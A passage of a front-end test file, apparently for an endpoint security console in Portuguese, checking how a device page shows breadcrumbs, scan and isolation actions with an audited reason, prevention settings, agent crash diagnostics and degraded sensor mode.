    expect(within(trail).getByRole('link', { name: 'Dispositivos' })).toHaveAttribute('href', '/devices');
    expect(within(trail).getByText('Visão geral')).toHaveAttribute('aria-current', 'page');
    expect(within(trail).getByRole('link', { name: 'Voltar' })).toHaveAttribute('href', '/devices');
    expect(screen.getByText('Host isolado da rede')).toBeInTheDocument();
  });

  it('an unknown or foreign device keeps the trail and a neutral message', async () => {
    installFetch([...sessionRoutes('viewer'), ['GET', '/api/devices/zz', () => json(404, { error: { code: 'not_found', message: 'x' } })]]);
    renderApp('/devices/zz');
    expect(await screen.findByText('Item não encontrado')).toBeInTheDocument();
    expect(within(screen.getByRole('navigation', { name: 'Trilha de navegação' })).getByRole('link', { name: 'Dispositivos' })).toBeInTheDocument();
  });
});

describe('Dispositivo: resumo e ações rápidas', () => {
  it('the overview leads with the key facts and folds the identifiers', async () => {
    installFetch([...sessionRoutes('viewer'), ...deviceRoutes()]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText('Sistema operacional')).toBeVisible();
    expect(within(summary).getByText('Último contato')).toBeVisible();
    expect(within(summary).getByText('Mais detalhes')).toBeInTheDocument();
    // A viewer gets no response buttons and no administration tab.
    expect(screen.queryByRole('button', { name: 'Isolar host' })).not.toBeInTheDocument();
    expect(screen.queryByRole('tab', { name: 'Administração' })).not.toBeInTheDocument();
  });

  it('a scan from the header is a plain confirmation; isolating asks for the reason', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('responder'),
      ...deviceRoutes(),
      ['POST', '/api/devices/d1/actions', () => json(201, { id: 'a1', state: 'queued', result: {} })],
    ]);
    renderApp('/devices/d1');
    await user.click(await screen.findByText('Ações do dispositivo', { exact: true }));
    await user.click(screen.getByRole('button', { name: 'Varredura agora' }));
    let dialog = screen.getByRole('dialog', { name: /Varredura antivírus em web-01/ });
    expect(within(dialog).queryByLabelText(/Motivo/)).toBeNull();
    await user.click(within(dialog).getByRole('button', { name: 'Iniciar varredura' }));
    expect(await screen.findByText(/Varredura pedida ao agente de web-01/)).toBeInTheDocument();
    expect(mock.to('POST', '/api/devices/d1/actions')[0].body).toEqual({
      app_id: 'AV',
      kind: 'ScanNow',
      payload: {},
      reason: 'Varredura antivírus sob demanda (rotina, pelo console)',
    });

    await user.click(screen.getByRole('button', { name: 'Isolar host' }));
    dialog = screen.getByRole('dialog', { name: /Isolar web-01 da rede/ });
    const confirm = within(dialog).getByRole('button', { name: 'Isolar' });
    expect(confirm).toBeDisabled(); // no reason yet
    await user.type(within(dialog).getByLabelText('Motivo (fica na auditoria)'), 'contenção do incidente 42');
    await user.click(confirm);
    await vi.waitFor(() => expect(mock.to('POST', '/api/devices/d1/actions')).toHaveLength(2));
    expect(mock.to('POST', '/api/devices/d1/actions')[1].body).toEqual({
      app_id: 'ISOLATION',
      kind: 'Isolation',
      payload: { enabled: true },
      reason: 'contenção do incidente 42',
    });
  });
});

describe('Dispositivo: prevenção efetiva e pânicos do agente', () => {
  const crashCheck = {
    key: 'crashes',
    state: 'warning',
    codes: ['crash_new'],
    metrics: {
      crashCount: 2,
      lastCrashAt: 1761955200,
      crashComponent: 'sensor-agentd',
      crashVersion: '3.0.0',
      crashLocation: 'crates/linux/14_agent_daemon/x.rs:10:5',
      newCrashAt: 1761955300,
    },
  };

  it('shows the prevention state, a new panic and the hosts with the same one', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          health: { ...HEALTH_DETAIL, reasons: ['crash_new'], checks: [...HEALTH_DETAIL.checks, crashCheck] },
          prevention: {
            state: 'requested_without_opt_in',
            source: 'policy',
            opt_in: false,
            requested: ['onaccess.block', 'response.kill_enforce'],
            suppressed: null,
            forced_by_package: null,
            policy_rev: '7-abc',
            applied: false,
          },
          crash_peers: 3,
        } as object),
      ),
    ]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText('Prevenção')).toBeVisible();
    expect(within(summary).getByText('Pedida sem aceite')).toHaveAttribute('title', expect.stringMatching(/prevention\.opt_in/));
    expect(
      within(summary).getByText(/bloqueio on-access, encerramento pelas regras · pela política, aguardando o agente aplicar/),
    ).toBeInTheDocument();

    const user = userEvent.setup();
    await user.click(screen.getByRole('tab', { name: 'Diagnóstico' }));
    const checks = screen.getByRole('list', { name: 'Verificações de saúde que exigem atenção' });
    const crash = within(checks).getByText('Falhas do agente (pânicos)').closest('li')!;
    await user.click(within(crash).getByText('Métricas do agente'));
    expect(within(checks).getByText(/O agente entrou em pânico e reiniciou/)).toBeInTheDocument();
    expect(within(checks).getByText('crates/linux/14_agent_daemon/x.rs:10:5')).toBeInTheDocument();
    expect(screen.getByText(/O mesmo pânico \(sensor-agentd 3\.0\.0\) é o mais recente em 3 dispositivos/)).toBeInTheDocument();
  });

  it('active prevention from the agent verdict; one host is no group', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          health: { ...HEALTH_DETAIL, checks: [...HEALTH_DETAIL.checks, { ...crashCheck, state: 'ok', codes: ['crashes_recorded'] }] },
          prevention: {
            state: 'active',
            source: 'agent',
            opt_in: true,
            requested: ['onaccess.block'],
            suppressed: [],
            forced_by_package: [],
            policy_rev: '7-abc',
            applied: true,
          },
          crash_peers: 1,
        } as object),
      ),
    ]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText('Ativa')).toBeVisible();
    expect(within(summary).getByText(/^bloqueio on-access · informado pelo agente$/)).toBeInTheDocument();
    const user = userEvent.setup();
    await user.click(screen.getByRole('tab', { name: 'Diagnóstico' }));
    await user.click(screen.getByText(/Demais verificações \(/));
    expect(screen.getByText(/Há pânicos antigos registrados no host/)).toBeVisible();
    expect(screen.queryByText(/O mesmo pânico/)).not.toBeInTheDocument();
  });

  it('the agent suppressed what the policy asked; a package outside the standard is flagged', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          prevention: {
            state: 'requested_without_opt_in',
            source: 'agent',
            opt_in: false,
            requested: ['onaccess.block', 'response.kill_enforce', 'isolation.auto_enabled'],
            suppressed: ['response.kill_enforce'],
            forced_by_package: ['onaccess.block'],
            policy_rev: '7-abc',
            applied: true,
          },
          health: {
            ...HEALTH_DETAIL,
            checks: [
              ...HEALTH_DETAIL.checks,
              { key: 'services', state: 'ok', codes: ['services_ok'], metrics: { sensorRestarts: 0, sensorPlannedRestarts: 2 } },
            ],
          },
        } as object),
      ),
    ]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText('Pedida sem aceite')).toBeVisible();
    expect(within(summary).getByText(/^encerramento pelas regras · informado pelo agente$/)).toBeInTheDocument();
    expect(within(summary).getByText('Pacote fora do padrão: bloqueio on-access')).toBeInTheDocument();
    const user = userEvent.setup();
    await user.click(screen.getByRole('tab', { name: 'Diagnóstico' }));
    await user.click(screen.getByText(/Demais verificações \(/));
    const checks = screen.getByRole('list', { name: 'Demais verificações de saúde' });
    const services = within(checks).getByText('Serviços estáveis').closest('.check-row')!;
    await user.click(within(services as HTMLElement).getByText('Métricas do agente'));
    expect(within(checks).getByText(/Reinícios planejados na última hora/)).toBeVisible();
    expect(within(checks).getByText('Serviços estáveis')).toBeInTheDocument();
  });

  it('the network response flags held back without the acceptance have their own names', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          prevention: {
            state: 'requested_without_opt_in',
            source: 'agent',
            opt_in: false,
            requested: ['response.network_block_enforce', 'response.process_isolation_enforce'],
            suppressed: ['response.network_block_enforce', 'response.process_isolation_enforce'],
            forced_by_package: null,
            policy_rev: '8-abc',
            applied: true,
          },
        } as object),
      ),
    ]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText(/bloqueio do IP remoto pelas regras/)).toBeInTheDocument();
    expect(within(summary).getByText(/isolamento de rede do processo pelas regras/)).toBeInTheDocument();
    expect(within(summary).queryByText(/response\.network_block_enforce/)).not.toBeInTheDocument();
  });

  it('no prevention field (Windows, older platform): no row', async () => {
    installFetch([...sessionRoutes('viewer'), ...deviceRoutes(deviceFixture({ prevention: null } as object))]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).queryByText('Prevenção')).not.toBeInTheDocument();
  });
});

describe('Dispositivo: sensor em modo degradado', () => {
  it('shows the degraded mode with its reasons, in the summary and in the health check', async () => {
    installFetch([
      ...sessionRoutes('viewer'),
      ...deviceRoutes(
        deviceFixture({
          status: { sensorMode: { state: 'degraded', reasons: 'kernel_btf,new_check', since: '1761300000' } },
          health: {
            ...HEALTH_DETAIL,
            reasons: ['sensor_degraded'],
            checks: HEALTH_DETAIL.checks.map((c) =>
              c.key === 'sensor'
                ? {
                    key: 'sensor',
                    state: 'warning',
                    codes: ['sensor_degraded'],
                    metrics: { sensorModeReasons: ['kernel_btf', 'new_check'], sensorModeSince: 1761300000 },
                  }
                : c,
            ),
          },
        } as object),
      ),
    ]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).getByText('Modo degradado')).toBeVisible();
    expect(within(summary).getByText(/kernel sem BTF utilizável, new_check · desde/)).toBeInTheDocument();
    await userEvent.setup().click(screen.getByRole('tab', { name: 'Diagnóstico' }));
    const checks = screen.getByRole('list', { name: 'Verificações de saúde que exigem atenção' });
    expect(within(checks).getByText('Sensor em modo degradado: kernel sem BTF utilizável, new_check')).toBeInTheDocument();
    expect(within(checks).queryByText(/desconectado/)).not.toBeInTheDocument();
  });

  it('a normal host has no degraded row', async () => {
    installFetch([...sessionRoutes('viewer'), ...deviceRoutes(deviceFixture({ status: { sensorMode: {} } } as object))]);
    renderApp('/devices/d1');
    const summary = await screen.findByRole('region', { name: 'Identificação e estado' });
    expect(within(summary).queryByText('Modo degradado')).not.toBeInTheDocument();
  });
});
